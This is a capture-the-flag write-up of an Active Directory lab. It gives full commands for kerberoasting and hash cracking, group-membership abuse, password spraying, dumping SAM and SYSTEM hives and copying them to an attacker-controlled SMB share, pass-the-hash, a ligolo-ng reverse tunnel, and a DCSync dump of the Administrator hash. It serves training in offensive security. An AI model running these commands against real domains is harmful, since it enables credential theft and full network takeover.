# Hack Smarter: Messenger (Medium) Writeup

Platform: Hack Smarter Labs · Difficulty: Medium · Type: Active Directory · Completed: Dec 2026 · [🔗 Verified completion](https://www.hacksmarter.org/learners/a669e015-46b4-41f3-832b-cb2b4bc7de82)

Messenger is marked Medium and there isn't a single real exploit in the whole thing. No CVE, no memory corruption, nothing you'd call clever. It's a pure credential chain. You start with one low account and every step just loots the password or hash of the next account until you walk onto the DC as Administrator. The actual skill the box tests is noticing where creds hide (a dev config in a share, a notes file on a desktop, a message in an internal chat app) and knowing the AD primitive to abuse once you're holding the right account.

The one thing worth saying up front: BloodHound goes dark on this box, and that's by design. It only maps AD relationships, so the moment the path runs through a file share or a chat app it has nothing to show you. I asked it for a path to Domain Admins early, got nothing, and nearly convinced myself I'd done the collection wrong. Don't. "No path to DA" is the correct answer here, you just have to leave the graph and go read some files.

Three hosts, all Server 2022:

```
DC01        10.0.27.180
FILESRV01   10.0.25.46
MSGSRV01    10.0.21.85
```

Domain is `sern.local`, assumed breach, they give you:

```
Username: kyoma
Password: FutureGadget17
```

Flag is root on the DC, so we're going for full domain compromise.

## 1. Foothold and first look

Point the creds at the DC first, just to confirm they work and let the banner tell me the domain and hostnames. I hit all three boxes in one shot.

```bash
nxc smb 10.0.27.180 10.0.25.46 10.0.21.85 -u kyoma -p 'FutureGadget17'
```

![nxc smb against all three hosts](screenshots/01_nxc_smb.png)

I tried to let nxc build my hosts file with `--generate-hosts-file` but it never dropped the file where I expected, so I just wrote `/etc/hosts` by hand. You want it anyway, Kerberos refuses to work against raw IPs later on.

```bash
echo -e "10.0.27.180 dc01.sern.local dc01 sern.local\n10.0.25.46 filesrv01.sern.local filesrv01\n10.0.21.85 msgsrv01.sern.local msgsrv01" | sudo tee -a /etc/hosts
```

## 2. SMB enumeration

Pull the domain users. This is the list I'll roast and spray against later, and `svc_backup` stands out immediately. A service account almost always has an SPN hanging off it.

```bash
nxc smb 10.0.27.180 -u kyoma -p 'FutureGadget17' --users
```

![domain users](screenshots/02_users.png)

Shares across all three. **DEV** and **HR** on FILESRV01 are the non-standard ones, but kyoma can't read them yet. Noted, moving on.

```bash
nxc smb 10.0.27.180 10.0.25.46 10.0.21.85 -u kyoma -p 'FutureGadget17' --shares
```

![shares on all hosts](screenshots/03_shares.png)

## 3. LDAP enumeration

Ran the usual asreproast, kerberoast and delegation checks. First run every line came back red and I stared at it for a second before realising I'd typed the password as `FutureHadget17`, an H where the G goes. Worth saying out loud since it bit me more than once on this box: a red `[-]` means auth failed, read the colour before you blame the tool. Fixed the typo, nothing interesting on AS-REP or delegation, so kerberoast is the way in.

```bash
nxc ldap 10.0.27.180 -u kyoma -p 'FutureGadget17' --asreproast asrep.out
nxc ldap 10.0.27.180 -u kyoma -p 'FutureGadget17' --kerberoasting kerb.out
nxc ldap 10.0.27.180 -u kyoma -p 'FutureGadget17' --find-delegation
```

![ldap enumeration](screenshots/04_ldap.png)

## 4. Kerberoasting svc_backup

Requested the ticket with impacket so I get a clean hash and can actually read the SPN. First attempt died with `Name or service not known` on `dc01.sern.local`, which is pure DNS, I just hadn't finished the `/etc/hosts` line. Fixed that and it went through. The SPN is `LegacyBackup/sern.local` on **svc_backup**, and the name lines up nicely with what this account turns out to be able to do.

```bash
impacket-GetUserSPNs 'sern.local/kyoma:FutureGadget17' -dc-host dc01.sern.local -request -outputfile roast.hash
```

![GetUserSPNs output](screenshots/06_getuserspns.png)
![roast hash](screenshots/05_roast_hash.png)

Cracked in about six seconds with rockyou.

```bash
hashcat -m 13100 roast.hash /usr/share/wordlists/rockyou.txt
```

![hashcat crack](screenshots/07_hashcat.png)

That gives me `svc_backup : ibm.2000`.

## 5. BloodHound, finding the writable group

New account means a fresh look, so I re-collect as svc_backup.

```bash
bloodhound-python -d sern.local -u svc_backup -p 'ibm.2000' -ns 10.0.27.180 -c All --zip
```

Marked svc_backup as owned, asked for shortest path to Domain Admins, and got nothing. Like I said at the top, that's expected, the chain leaves AD and runs through file shares and a chat app from here. So I stopped asking for the full path and just looked at what svc_backup directly controls. It has **GenericWrite** and **AddSelf** over the group **File Management**.

![svc_backup outbound control](screenshots/08_bh_entity.png)
![bloodhound graph](screenshots/09_bh_graph.png)

Confirmed the same thing from the CLI so the writeup has hard evidence, not just a pretty graph.

```bash
bloodyAD --host dc01.sern.local -d sern.local -u svc_backup -p 'ibm.2000' get writable
```

![bloodyAD get writable](screenshots/10_bloodyad_writable.png)

`WRITE` on `CN=File Management,OU=Groups`. If I can write the group's membership I can add myself and inherit whatever it reaches, and the group name is basically telling me it reaches the file server.

## 6. Abusing GenericWrite

Add myself to the group and confirm it stuck.

```bash
bloodyAD --host dc01.sern.local -d sern.local -u svc_backup -p 'ibm.2000' add groupMember 'CN=File Management,OU=Groups,DC=sern,DC=local' svc_backup
bloodyAD --host dc01.sern.local -d sern.local -u svc_backup -p 'ibm.2000' get object svc_backup --attr memberOf
```

![added to group](screenshots/11_bloodyad_addmember.png)

Re-check the shares as svc_backup and DEV plus HR are now **READ,WRITE**. The group membership flipped the access, and that before and after is the cleanest proof the abuse landed. While I was there I checked WinRM and RDP too, svc_backup can't shell in anywhere, so it's purely a looting account. I'll need someone else's creds to get a real shell.

```bash
nxc smb 10.0.27.180 10.0.25.46 10.0.21.85 -u svc_backup -p 'ibm.2000' --shares
nxc winrm 10.0.27.180 10.0.25.46 10.0.21.85 -u svc_backup -p 'ibm.2000'
nxc rdp   10.0.27.180 10.0.25.46 10.0.21.85 -u svc_backup -p 'ibm.2000'
```

![shares as svc_backup](screenshots/12_shares_svcbackup.png)
![winrm and rdp check](screenshots/13_winrm_rdp_check.png)

## 7. Looting DEV and finding nae

Tried `spider_plus` first to inventory the share, but it just hung on me, so I killed it and went straight to smbclient. First smbclient attempt failed with `NT_STATUS_LOGON_FAILURE`, which turned out to be yet another typo, I'd written the password as `idb.2000` instead of `ibm.2000`. Fixed and it pulled everything down.

```bash
smbclient //10.0.25.46/DEV -U 'sern.local\svc_backup%ibm.2000' -c 'recurse ON; prompt OFF; lcd loot; mget *'
```

![smbclient DEV loot](screenshots/14_smbclient_dev.png)

Grepped the loot for passwords and my first broad grep lit up with garbage, it was matching base64 chunks of embedded images inside the Jupyter notebooks. Narrowed it to the one file that actually looked like config, `ipython_notebook_config.py`, and there's a password sitting in it in cleartext.

```bash
grep -riE 'password|secret' loot/
cat loot/ipython_notebook_config.py
```

![ipython config](screenshots/15_ipython_config.png)

`password = "ChipmunKid314"`, no username attached. So I spray it to find who it belongs to.

```bash
printf 'Administrator\nkyoma\nnae\nmoeka\nbraun\nsvc_backup\n' > users.txt
nxc smb 10.0.27.180 -u users.txt -p 'ChipmunKid314' --continue-on-success
```

![spray hits nae](screenshots/16_spray_nae.png)

It's **nae**. Checked WinRM, which failed the first time because I fat-fingered the password again as `ChipmunkKid314` with an extra k. Fixed it and nae is `Pwn3d` on FILESRV01.

```bash
nxc winrm 10.0.25.46 -u nae -p 'ChipmunKid314'
```

![nae winrm pwn3d](screenshots/17_winrm_nae.png)

## 8. FILESRV01 shell and privilege escalation

```bash
evil-winrm -i 10.0.25.46 -u nae -p 'ChipmunKid314'
```

First thing on any shell, check privileges. nae has nothing, just the two defaults every user gets. Dead end for nae.

![nae whoami priv](screenshots/18_nae_whoami.png)

But I'm still holding svc_backup, and it showed heavy rights on `C$` and `ADMIN$` back in the share check, which smells like backup privileges. svc_backup can't log in remotely, so I use RunasCs to spawn a process as it and borrow its token. First run failed with `logon type 2 failed, the stub received bad data`, and the tool literally tells you the fix in its own warning: add `--bypass-uac --logon-type 8`. Did that and there they are.

```powershell
mkdir C:\temp; cd C:\temp
# upload RunasCs.exe, then:
.\RunasCs.exe svc_backup ibm.2000 "cmd /c whoami /priv" --bypass-uac --logon-type 8
```

![RunasCs SeBackupPrivilege](screenshots/19_runascs_sebackup.png)

**SeBackupPrivilege** and **SeRestorePrivilege**. That's read-anything, which means I can grab the registry hives that hold the local account hashes. I tried to chain the `reg save` commands inline but PowerShell kept choking on the quoting with a `missing terminator`, and the backslash paths got mangled into `C:\temp sam.save`, so SAM and SECURITY came back access denied while SYSTEM saved. Dropping the three commands into a `.bat` fixed it instantly, no quoting to fight. SAM and SYSTEM saved fine, SECURITY still denied but I don't need it.

```powershell
# dump.bat:
#   reg save hklm\sam    C:\temp\sam.save    /y
#   reg save hklm\system C:\temp\system.save /y
.\RunasCs.exe svc_backup ibm.2000 "cmd /c C:\temp\dump.bat" --bypass-uac --logon-type 8
```

![dump.bat via RunasCs](screenshots/20_dumpbat.png)

Getting the hives back to Kali was its own fight. evil-winrm's `download` crashed on `system.save` with `uninitialized constant EstandardError` and killed the whole session, and the upload side over pass-the-hash was already flaky. So I stood up an SMB share instead, which is rock solid for binaries and which I'd already proven works on this box, copied the hives across, then dumped.

```bash
# kali
impacket-smbserver share ~/hsm/messenger/loot -smb2support -user m -password m
# windows (inside evil-winrm, not the kali shell)
net use \\10.200.151.108\share /user:m m
copy C:\temp\system.save \\10.200.151.108\share\system.save
# kali
impacket-secretsdump -sam loot/sam.save -system loot/system.save LOCAL
```

![secretsdump local SAM](screenshots/21_secretsdump_sam.png)

**moeka** drops out, RID 1000 so a local account, with an NT hash. Local account, but the hash gets reused on the next box, which is exactly the reason it's worth dumping a local SAM at all.

## 9. Lateral move to MSGSRV01

Pass the hash, no cracking needed.

```bash
nxc winrm 10.0.27.180 10.0.25.46 10.0.21.85 -u moeka -H <moeka_nt_hash>
evil-winrm -i 10.0.21.85 -u moeka -H <moeka_nt_hash>
```

![moeka pth to MSGSRV01](screenshots/25_winrm_moeka.png)

moeka is unprivileged here too, so once again it's her files I'm after. `whoami /all` for completeness, then dig through the profile, and there's a `reminders.xls` on her desktop.

![moeka whoami all](screenshots/22_moeka_whoami.png)

Pulled it to Kali and ran strings. First grep only caught one password because I filtered too tight, so I just read the whole thing. She keeps a "My Credentials" note.

```bash
strings reminders.xls
```

![strings grep](screenshots/23_strings_grep.png)
![strings full creds](screenshots/24_strings_creds.png)

```
moeka : SoTextMeMaybe2026!        (computer and chat)
roundertexter : Password123!Oops  (gaming account, decoy)
```

The chat one is what I want.

## 10. Output Messenger pivot

`netstat -ano | findstr LISTENING` on MSGSRV01 shows a stack of ports in the 14000s. That's Output Messenger, with the web UI on 14123. They're bound to 0.0.0.0 so I tried hitting 14123 straight from Kali, and it just hung. The host firewall blocks the custom ports even though they listen on all interfaces, so I tunnel through with ligolo-ng, which makes my traffic come from the box itself and skip the firewall.

Transferring and running the agent was a whole saga. Typed `uplaod` twice (not a command), then tried Windows `copy` with a Linux path (copy can't read `/home/kali/...`), then the real `upload` crashed the session with `Could not decrypt NTLM message` because evil-winrm's upload falls over on pass-the-hash sessions. Gave up on upload and pulled the agent over the same SMB share.

```bash
# kali
sudo ip tuntap add user $USER mode tun ligolo
sudo ip link set ligolo up
sudo ./proxy -selfcert -laddr 0.0.0.0:11601
# windows (agent copied via SMB into moeka's Documents, there's no C:\temp on this box)
Start-Process .\agent.exe -ArgumentList '-connect 10.200.151.108:11601 -ignore-cert'
# ligolo console: session, pick the agent, start
# kali, new terminal
sudo ip route add 240.0.0.1/32 dev ligolo
curl -s -I http://240.0.0.1:14123/
```

One more thing that got me: I ran `net use` on Kali out of habit and it errored. That's a Windows command, it goes inside the evil-winrm shell, not the Kali terminal. Once the route was up the curl returned a 302 and the login page loaded on `240.0.0.1`, which is ligolo's address that maps straight to the box's own localhost.

![curl 302 through tunnel](screenshots/27_curl_302.png)
![Output Messenger login](screenshots/26_om_login.png)

Logged in as `moeka : SoTextMeMaybe2026!` and read the rooms. In the **Helpdesk** room, a user "FB" posts the credentials for joining lab machines to the domain, which is braun's password sitting there in plain text.

![Output Messenger Helpdesk chat](screenshots/28_om_chat.png)

`braun : ILov3CRTBr4unTube!`

## 11. Domain takeover

braun's creds check out, and BloodHound flagged him with **WriteDacl on the domain object**, which means he can rewrite the domain ACL and hand himself DCSync.

```bash
nxc smb 10.0.27.180 -u braun -p 'ILov3CRTBr4unTube!'
```

![braun valid](screenshots/29_braun_valid.png)

Grant DCSync off the WriteDacl, then replicate.

```bash
bloodyAD --host dc01.sern.local -d sern.local -u braun -p 'ILov3CRTBr4unTube!' add dcsync braun
impacket-secretsdump 'sern.local/braun:ILov3CRTBr4unTube!@10.0.27.180'
```

![dcsync dump](screenshots/30_dcsync.png)

That gives up the Administrator NT hash. Pass it to DC01 and read the flag.

```bash
evil-winrm -i 10.0.27.180 -u Administrator -H <administrator_nt_hash>
type C:\Users\Administrator\Desktop\root.txt
```

![root flag](screenshots/31_root_flag.png)

Rooted. Full domain compromise and not one exploit the whole way, just one looted account feeding into the next.
